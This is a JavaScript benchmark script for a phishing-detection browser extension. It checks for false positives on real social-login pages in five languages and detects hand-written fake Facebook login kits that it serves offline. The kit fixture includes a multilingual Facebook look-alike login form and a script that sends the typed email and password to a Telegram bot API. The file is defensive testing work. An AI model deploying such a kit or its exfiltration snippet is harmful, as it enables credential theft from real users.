// Hamyra Shield: login-page regression, in two parts.
//
//   node benchmark/fp-social-login.mjs                 (both parts)
//   node benchmark/fp-social-login.mjs --skip-real     (offline part only)
//   node benchmark/fp-social-login.mjs --skip-kits     (real sites only)
//
// Part A — false positives on REAL legitimate login pages (real network). Sites whose sign-in page
//   offers "Continue with Google / Facebook / Apple", in English, Chinese, Japanese, Korean and
//   Bangla, each opened in a browser whose locale matches. When no password field is visible the
//   site's own "Log in" button is clicked (and "password login" where the site hides it), because a
//   login pop-up is what made the Bilibili warning intermittent. Expected verdict: no warning.
//
// Part B — detection safety, fully OFFLINE (no real site is contacted: every hostname resolves to
//   127.0.0.1 and every page is served from memory). Fake Facebook login kits written in the same
//   five languages, on free hosts, on look-alike domains and on an unrelated (hacked-looking) site:
//   expected verdict warn or block. Next to them, control pages: an ordinary shop's own login with
//   Google / Facebook / Apple buttons, in the same languages and on the same kinds of host:
//   expected verdict none. The kits and controls were written before the first run and are not
//   tuned to the results.
//
// Every warning is reported with the rule that fired (data-rule / data-reason / data-brand that
// content.js puts on the warning element), so a false positive points at the rule to fix.
// Safety: Part A only visits well-known legitimate sites. Nothing is typed into any page. Headless
// Chromium with a throw-away profile, never the owner's browser.
import { createRequire } from "node:module";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { fileURLToPath } from "node:url";

const extDir = path.resolve(path.dirname(fileURLToPath(import.meta.url)), "..");
const require = createRequire(path.join(extDir, "package.json"));
const { chromium } = require("playwright-core");
const { findChromium } = await import("file:///" + path.join(extDir, "test/chromium.mjs").replace(/\\/g, "/"));
const manifest = JSON.parse(fs.readFileSync(path.join(extDir, "manifest.json"), "utf8"));
const args = process.argv.slice(2);
const SKIP_REAL = args.includes("--skip-real"), SKIP_KITS = args.includes("--skip-kits");
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
const t0 = Date.now();
const log = (...a) => console.log(`[${((Date.now() - t0) / 1000).toFixed(0)}s]`, ...a);
const within = (p, ms) => Promise.race([p, new Promise((_, rej) => setTimeout(() => rej(new Error("timeout")), ms))]);

// ------------------------------------------------------------------ Part A: real login pages
const LOCALE = { en: "en-US", zh: "zh-CN", ja: "ja-JP", ko: "ko-KR", bn: "bn-BD" };
const REAL = {
  en: ["https://www.pinterest.com/login/", "https://medium.com/m/signin", "https://accounts.spotify.com/en/login", "https://www.canva.com/login",
    "https://www.dropbox.com/login", "https://www.tiktok.com/login", "https://www.reddit.com/login/", "https://www.imdb.com/registration/signin",
    "https://zoom.us/signin", "https://trello.com/login", "https://www.notion.so/login", "https://www.figma.com/login",
    "https://www.udemy.com/join/login-popup/", "https://www.coursera.org/?authMode=login", "https://stackoverflow.com/users/login",
    "https://www.quora.com/", "https://www.airbnb.com/login", "https://www.duolingo.com/log-in", "https://www.yelp.com/login",
    "https://www.etsy.com/signin", "https://soundcloud.com/signin", "https://www.goodreads.com/user/sign_in", "https://www.kaggle.com/account/login",
    "https://dev.to/enter", "https://www.scribd.com/login", "https://www.fiverr.com/login", "https://www.change.org/login",
    "https://www.grammarly.com/signin", "https://www.producthunt.com/login", "https://www.tripadvisor.com/"],
  zh: ["https://passport.weibo.com/sso/signin", "https://www.zhihu.com/signin", "https://passport.bilibili.com/login",
    "https://accounts.douban.com/passport/login", "https://passport.baidu.com/v2/?login", "https://www.xiaohongshu.com/explore",
    "https://passport.jd.com/new/login.aspx", "https://login.taobao.com/", "https://www.iqiyi.com/", "https://www.163.com/"],
  ja: ["https://accounts.pixiv.net/login", "https://note.com/login", "https://jp.mercari.com/", "https://login.yahoo.co.jp/config/login",
    "https://account.nicovideo.jp/login", "https://www.dmm.com/my/-/login/", "https://cookpad.com/jp", "https://www.rakuten.co.jp/",
    "https://qiita.com/login", "https://zenn.dev/enter"],
  ko: ["https://nid.naver.com/nidlogin.login", "https://accounts.kakao.com/login", "https://login.coupang.com/login/login.pang",
    "https://www.daum.net/", "https://login.11st.co.kr/auth/front/login.tmall", "https://www.gmarket.co.kr/", "https://www.musinsa.com/auth/login",
    "https://www.yanolja.com/", "https://velog.io/", "https://www.wanted.co.kr/"],
  bn: ["https://member.daraz.com.bd/user/login", "https://www.rokomari.com/login", "https://bikroy.com/bn/login", "https://chaldal.com/",
    "https://www.foodpanda.com.bd/login/new", "https://www.othoba.com/login", "https://10minuteschool.com/auth/login", "https://www.prothomalo.com/",
    "https://shikho.com/", "https://www.bdjobs.com/", "https://www.pickaboo.com/", "https://www.ajkerdeal.com/"],
};

const LOGIN_TRIGGER = /^\s*(log ?in|sign ?in|login|log in or sign up|登录|登入|登录\/注册|ログイン|로그인|লগ ?ইন|লগইন|সাইন ?ইন)\s*$/i;
const PASSWORD_TAB = /^\s*(password login|use password|log in with password|密码登录|账号登录|パスワードでログイン|비밀번호 로그인|ID 로그인|পাসওয়ার্ড দিয়ে লগইন)\s*$/i;

// what is on the page: password field, social-login buttons, Hamyra's verdict and the rule that fired
const probe = () => {
  const vis = (e) => { const r = e.getBoundingClientRect(); return r.width > 0 && r.height > 0; };
  const pw = [...document.querySelectorAll("input[type=password]")].filter(vis).length;
  const social = new Set();
  for (const e of document.querySelectorAll("a, button, [role=button], img[alt], iframe[src*='accounts.google.com']")) {
    const t = `${e.getAttribute("aria-label") || ""} ${e.alt || ""} ${(e.textContent || "").slice(0, 80)} ${e.src || ""}`;
    for (const b of ["Google", "Facebook", "Apple"]) if (new RegExp(b, "i").test(t)) social.add(b);
  }
  const h = document.querySelector("hamyra-shield-alert");
  const a = (n) => (h ? h.getAttribute(n) : null);
  return { title: document.title.slice(0, 70), href: location.href, pw, social: [...social],
    level: a("data-level"), rule: a("data-rule"), reason: a("data-reason"), brand: a("data-brand") };
};

async function launch(locale, extra = []) {
  const ctx = await chromium.launchPersistentContext(fs.mkdtempSync(path.join(os.tmpdir(), "hs-login-")), {
    executablePath: findChromium(), headless: false, locale, viewport: { width: 1280, height: 860 }, acceptDownloads: false,
    userAgent: "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/149.0 Safari/537.36",
    args: ["--headless=new", `--lang=${locale}`, `--disable-extensions-except=${extDir}`, `--load-extension=${extDir}`, ...extra] });
  let [sw] = ctx.serviceWorkers(); if (!sw) sw = await ctx.waitForEvent("serviceworker", { timeout: 20000 });
  for (let i = 0; i < 240 && !(await sw.evaluate(() => chrome.storage.local.get("blocklistVersion"))).blocklistVersion; i++) await sleep(250);
  return ctx;
}

// every step has its own timeout and the whole visit a hard cap, so one stuck page cannot stall the run
async function visit(ctx, url, opts = {}) {
  const r = { url };
  const p = await within(ctx.newPage(), 15000).catch(() => null);
  if (!p) return { ...r, err: "newPage timeout" };
  try { return await within(visitPage(p, r, opts), 75000); }
  catch (e) { return { ...r, err: `visit ${e.message}` }; }
  finally { await within(p.close(), 8000).catch(() => {}); }
}
async function visitPage(p, r, { clickLogin = true, wait = 4000 } = {}) {
  const url = r.url;
  p.on("dialog", (d) => d.dismiss().catch(() => {}));
  {
    await within(p.goto(url, { waitUntil: "load", timeout: 25000 }), 30000).catch((e) => { r.err = String(e.message).split("\n")[0].slice(0, 90); });
    await sleep(wait);
    if (clickLogin && !(await within(p.evaluate(() => !!document.querySelector("input[type=password]")), 5000).catch(() => true))) {
      r.clicked = await within(p.evaluate((src) => { const re = new RegExp(src, "i");
        const el = [...document.querySelectorAll("a,button,[role=button],span,div")].find((e) => e.children.length <= 2 && re.test(e.textContent || "") && e.getBoundingClientRect().width > 0);
        if (el) { el.click(); return true; } return false; }, LOGIN_TRIGGER.source), 8000).catch(() => false);
      if (r.clicked) await sleep(3000);
      await within(p.evaluate((src) => { const re = new RegExp(src, "i");
        const el = [...document.querySelectorAll("a,button,[role=button],span,div,li")].find((e) => e.children.length <= 2 && re.test(e.textContent || "") && e.getBoundingClientRect().width > 0);
        if (el) el.click(); }, PASSWORD_TAB.source), 8000).catch(() => {});
      await sleep(2500);
    }
    Object.assign(r, await within(p.evaluate(probe), 8000).catch(() => ({})));
  }
  return r;
}

// ------------------------------------------------------------------ Part B: offline kits + controls
const T = {
  en: { title: "Facebook - log in or sign up", h: "Log in to Facebook", user: "Email address or phone number", pass: "Password", btn: "Log in", forgot: "Forgotten password?", create: "Create new account" },
  zh: { title: "Facebook - 登录或注册", h: "登录 Facebook", user: "邮箱或手机号", pass: "密码", btn: "登录", forgot: "忘记密码？", create: "创建新账户" },
  ja: { title: "Facebook - ログインまたは登録", h: "Facebookにログイン", user: "メールアドレスまたは電話番号", pass: "パスワード", btn: "ログイン", forgot: "パスワードを忘れた場合", create: "新しいアカウントを作成" },
  ko: { title: "Facebook - 로그인 또는 가입", h: "Facebook에 로그인", user: "이메일 또는 전화번호", pass: "비밀번호", btn: "로그인", forgot: "비밀번호를 잊으셨나요?", create: "새 계정 만들기" },
  bn: { title: "ফেসবুক - লগ ইন বা সাইন আপ", h: "Facebook-এ লগ ইন করুন", user: "ইমেল ঠিকানা বা ফোন নম্বর", pass: "পাসওয়ার্ড", btn: "লগ ইন", forgot: "পাসওয়ার্ড ভুলে গেছেন?", create: "নতুন অ্যাকাউন্ট তৈরি করুন" },
};
const SHOP = {
  en: { title: "Sign in | Mitsuki Books", h: "Sign in to your account", user: "Email", pass: "Password", btn: "Sign in", or: "or", g: "Continue with Google", f: "Continue with Facebook", a: "Continue with Apple", foot: "Free delivery on orders over $30. Returns within 14 days." },
  zh: { title: "登录 | 美月书店", h: "登录您的账户", user: "邮箱", pass: "密码", btn: "登录", or: "或", g: "使用 Google 登录", f: "使用 Facebook 登录", a: "通过 Apple 登录", foot: "满 199 元免运费，14 天内可退货。" },
  ja: { title: "ログイン | 美月書店", h: "アカウントにログイン", user: "メールアドレス", pass: "パスワード", btn: "ログイン", or: "または", g: "Googleでログイン", f: "Facebookでログイン", a: "Appleでサインイン", foot: "3,000円以上のご注文で送料無料。" },
  ko: { title: "로그인 | 미츠키 북스", h: "계정에 로그인", user: "이메일", pass: "비밀번호", btn: "로그인", or: "또는", g: "Google로 계속하기", f: "Facebook으로 계속하기", a: "Apple로 계속하기", foot: "3만원 이상 무료배송, 14일 이내 반품 가능." },
  bn: { title: "লগইন | মিৎসুকি বুকস", h: "আপনার অ্যাকাউন্টে লগইন করুন", user: "ইমেইল", pass: "পাসওয়ার্ড", btn: "লগইন", or: "অথবা", g: "Google দিয়ে চালিয়ে যান", f: "Facebook দিয়ে চালিয়ে যান", a: "Apple দিয়ে চালিয়ে যান", foot: "৫০০ টাকার বেশি অর্ডারে ফ্রি ডেলিভারি।" },
};
const LOGO = "data:image/svg+xml;utf8," + encodeURIComponent('<svg xmlns="http://www.w3.org/2000/svg" width="40" height="40"><circle cx="20" cy="20" r="20" fill="#1877f2"/></svg>');
const page = (lang, title, body) => `<!doctype html><html lang="${lang}"><head><meta charset="utf-8"><title>${title}</title></head><body style="font-family:sans-serif">${body}</body></html>`;

// variant: "post" = classic kit posting to its own PHP; "telegram" = kit that sends to a Telegram bot
function kit(lang, variant) {
  const t = T[lang];
  const script = variant === "telegram"
    ? `<script>document.getElementById('f').addEventListener('submit',function(e){e.preventDefault();fetch('https://api.telegram.org/bot123456:AAE-xyz/sendMessage',{method:'POST',body:new URLSearchParams({chat_id:'1',text:this.email.value+':'+this.pass.value})})});</script>` : "";
  return page(lang, t.title, `<div style="max-width:400px;margin:60px auto;text-align:center">
    <img src="${LOGO}" alt="Facebook" width="60"><h2>${t.h}</h2>
    <form id="f" method="post" action="${variant === "telegram" ? "#" : "login.php"}">
      <input name="email" type="text" placeholder="${t.user}" style="display:block;width:100%;margin:8px 0;padding:12px">
      <input name="pass" type="password" placeholder="${t.pass}" style="display:block;width:100%;margin:8px 0;padding:12px">
      <button type="submit" style="width:100%;padding:12px;background:#1877f2;color:#fff">${t.btn}</button></form>
    <p><a href="#">${t.forgot}</a></p><hr><button>${t.create}</button><p style="font-size:12px">Meta © 2026</p></div>${script}`);
}
function shop(lang) {
  const s = SHOP[lang];
  return page(lang, s.title, `<header><b>${s.title.split("|")[1].trim()}</b> · <a href="/">Home</a> · <a href="/books">Books</a> · <a href="/cart">Cart</a></header>
    <main style="max-width:380px;margin:40px auto"><h1>${s.h}</h1>
    <form method="post" action="/session"><label>${s.user}<input name="email" type="email"></label><label>${s.pass}<input name="password" type="password"></label>
    <button type="submit">${s.btn}</button></form><p>${s.or}</p>
    <button class="social google"><img alt="Google" src="${LOGO}" width="16"> ${s.g}</button>
    <button class="social facebook"><img alt="Facebook" src="${LOGO}" width="16"> ${s.f}</button>
    <button class="social apple"><img alt="Apple" src="${LOGO}" width="16"> ${s.a}</button></main><footer>${s.foot}</footer>`);
}

// hosts: none of these is a real site; nothing is contacted (all resolve to 127.0.0.1, all served from memory)
const KIT_HOSTS = [
  { kind: "free host", host: (l) => `fb-login-${l}.pages.dev`, path: "/" },
  { kind: "free host", host: (l) => `account-help-${l}.weebly.com`, path: "/" },
  { kind: "look-alike", host: (l) => `facebook-security-${l}.com`, path: "/checkpoint/" },
  { kind: "look-alike", host: (l) => `faceb00k-${l}.net`, path: "/login/" },
  { kind: "unrelated site", host: (l) => `greenvalley-dental-${l}.com`, path: "/wp-content/fb/" },
];
const SHOP_HOSTS = [
  { kind: "own domain", host: (l) => `mitsuki-books-${l}.com`, path: "/login" },
  { kind: "free host", host: (l) => `mitsuki-books-${l}.pages.dev`, path: "/login" },
];

async function partB() {
  const ctx = await launch("en-US", ["--host-resolver-rules=MAP * 127.0.0.1"]);
  const served = new Map();
  await ctx.route("**/*", (route) => {
    const u = route.request().url();
    if (u.startsWith("chrome-extension:") || u.startsWith("data:")) return route.continue();
    const body = served.get(u.split("#")[0]);
    if (body) return route.fulfill({ status: 200, contentType: "text/html; charset=utf-8", body });
    return route.abort("blockedbyclient");      // nothing leaves the machine, the Telegram fetch included
  });
  const rows = [];
  for (const lang of Object.keys(T)) {
    for (const h of KIT_HOSTS) for (const variant of ["post", "telegram"]) {
      if (variant === "telegram" && h.kind !== "free host") continue;
      const url = `https://${h.host(lang)}${h.path}`; served.set(url, kit(lang, variant));
      rows.push({ group: "kit", expect: "warn/block", lang, kind: `${h.kind}${variant === "telegram" ? " + Telegram exfil" : ""}`, ...(await visit(ctx, url, { clickLogin: false, wait: 2500 })) });
    }
    for (const h of SHOP_HOSTS) {
      const url = `https://${h.host(lang)}${h.path}`; served.set(url, shop(lang));
      rows.push({ group: "control", expect: "none", lang, kind: h.kind, ...(await visit(ctx, url, { clickLogin: false, wait: 2500 })) });
    }
    log(`kits ${lang} done`);
  }
  await ctx.close();
  return rows;
}

// ------------------------------------------------------------------ run + report
const realRows = [], kitRows = SKIP_KITS ? [] : await partB();
if (!SKIP_REAL) for (const [lang, urls] of Object.entries(REAL)) {
  const ctx = await launch(LOCALE[lang]);
  for (const u of urls) { const r = { lang, ...(await visit(ctx, u)) }; realRows.push(r);
    log(`  ${lang} ${u} → ${r.err ? `not loaded (${r.err})` : r.level ? `${r.level} ${r.rule || ""} ${r.reason || ""} ${r.brand || ""}` : "none"}`); }
  await ctx.close(); log(`real ${lang}: ${urls.length} pages`);
}

const why = (r) => (r.level ? `${r.level}${r.rule ? ` · ${r.rule}` : ""}${r.reason ? ` · ${r.reason}` : ""}${r.brand ? ` · ${r.brand}` : ""}` : "none");
const used = realRows.filter((r) => !r.err && r.title !== undefined);
const fps = used.filter((r) => r.level);
const kits = kitRows.filter((r) => r.group === "kit"), ctl = kitRows.filter((r) => r.group === "control");
const caught = kits.filter((r) => r.level === "warn" || r.level === "block"), ctlFp = ctl.filter((r) => r.level);
const byLang = (rows, f) => Object.keys(LOCALE).map((l) => { const x = rows.filter((r) => r.lang === l); return `${l} ${x.filter(f).length}/${x.length}`; }).join(", ");
const date = new Date().toISOString().slice(0, 10);
const md = `# Login-page regression: social login, five languages, fake Facebook kits (Hamyra ${manifest.version}, ${date})

Generated by \`benchmark/fp-social-login.mjs\`. Chromium headless, throw-away profile, locale set per language.
Each verdict names the rule that fired (data-rule / data-reason / data-brand on the warning element).

## A. Real legitimate login pages (false positives)

${SKIP_REAL ? "Skipped." : `- Pages opened: ${realRows.length}; usable (loaded, readable): ${used.length}; unreachable or timed out: ${realRows.length - used.length}.
- With a visible password field after clicking the site's own Log in: ${used.filter((r) => r.pw).length}. With Google, Facebook or Apple buttons: ${used.filter((r) => r.social && r.social.length).length}.
- **False positives: ${fps.length}/${used.length}** (by language: ${byLang(used, (r) => r.level)}).
${fps.length ? fps.map((r) => `  - ${r.url} → **${why(r)}** (“${r.title}”)`).join("\n") : ""}
- Zero of n is not zero risk: with ${used.length} usable pages the 95% upper bound (rule of three) is about ${used.length ? (300 / used.length).toFixed(1) : "–"}%.

| lang | page | password field | social buttons | verdict |
|---|---|---|---|---|
${realRows.map((r) => `| ${r.lang} | ${r.url} | ${r.err ? "–" : r.pw ? "yes" : "no"} | ${r.err ? "–" : (r.social || []).join(", ") || "–"} | ${r.err ? `not loaded (${r.err})` : why(r)} |`).join("\n")}`}

## B. Offline: fake Facebook kits and look-alike controls (served from memory, no site contacted)

${SKIP_KITS ? "Skipped." : `- **Fake Facebook kits detected: ${caught.length}/${kits.length}** (blocks ${kits.filter((r) => r.level === "block").length}, warnings ${kits.filter((r) => r.level === "warn").length}; by language: ${byLang(kits, (r) => r.level)}).
- **Controls (a shop's own login with Google/Facebook/Apple buttons) warned: ${ctlFp.length}/${ctl.length}** (by language: ${byLang(ctl, (r) => r.level)}).

| group | lang | host type | url | verdict |
|---|---|---|---|---|
${kitRows.map((r) => `| ${r.group} | ${r.lang} | ${r.kind} | ${r.url} | ${r.err ? `error (${r.err})` : why(r)} |`).join("\n")}

These pages are hand-written, not captured kits: they test that the rules hold across languages and hosts.
The real-kit numbers are in historical-*.md (PhreshPhish).`}
`;
const out = path.join(extDir, "benchmark/results", `social-login-${manifest.version}-${date}.md`);
fs.writeFileSync(out, md);
log(`A: ${fps.length} FP / ${used.length} usable of ${realRows.length}; B: kits ${caught.length}/${kits.length}, control FP ${ctlFp.length}/${ctl.length}`);
log(`wrote ${path.relative(extDir, out)}`);
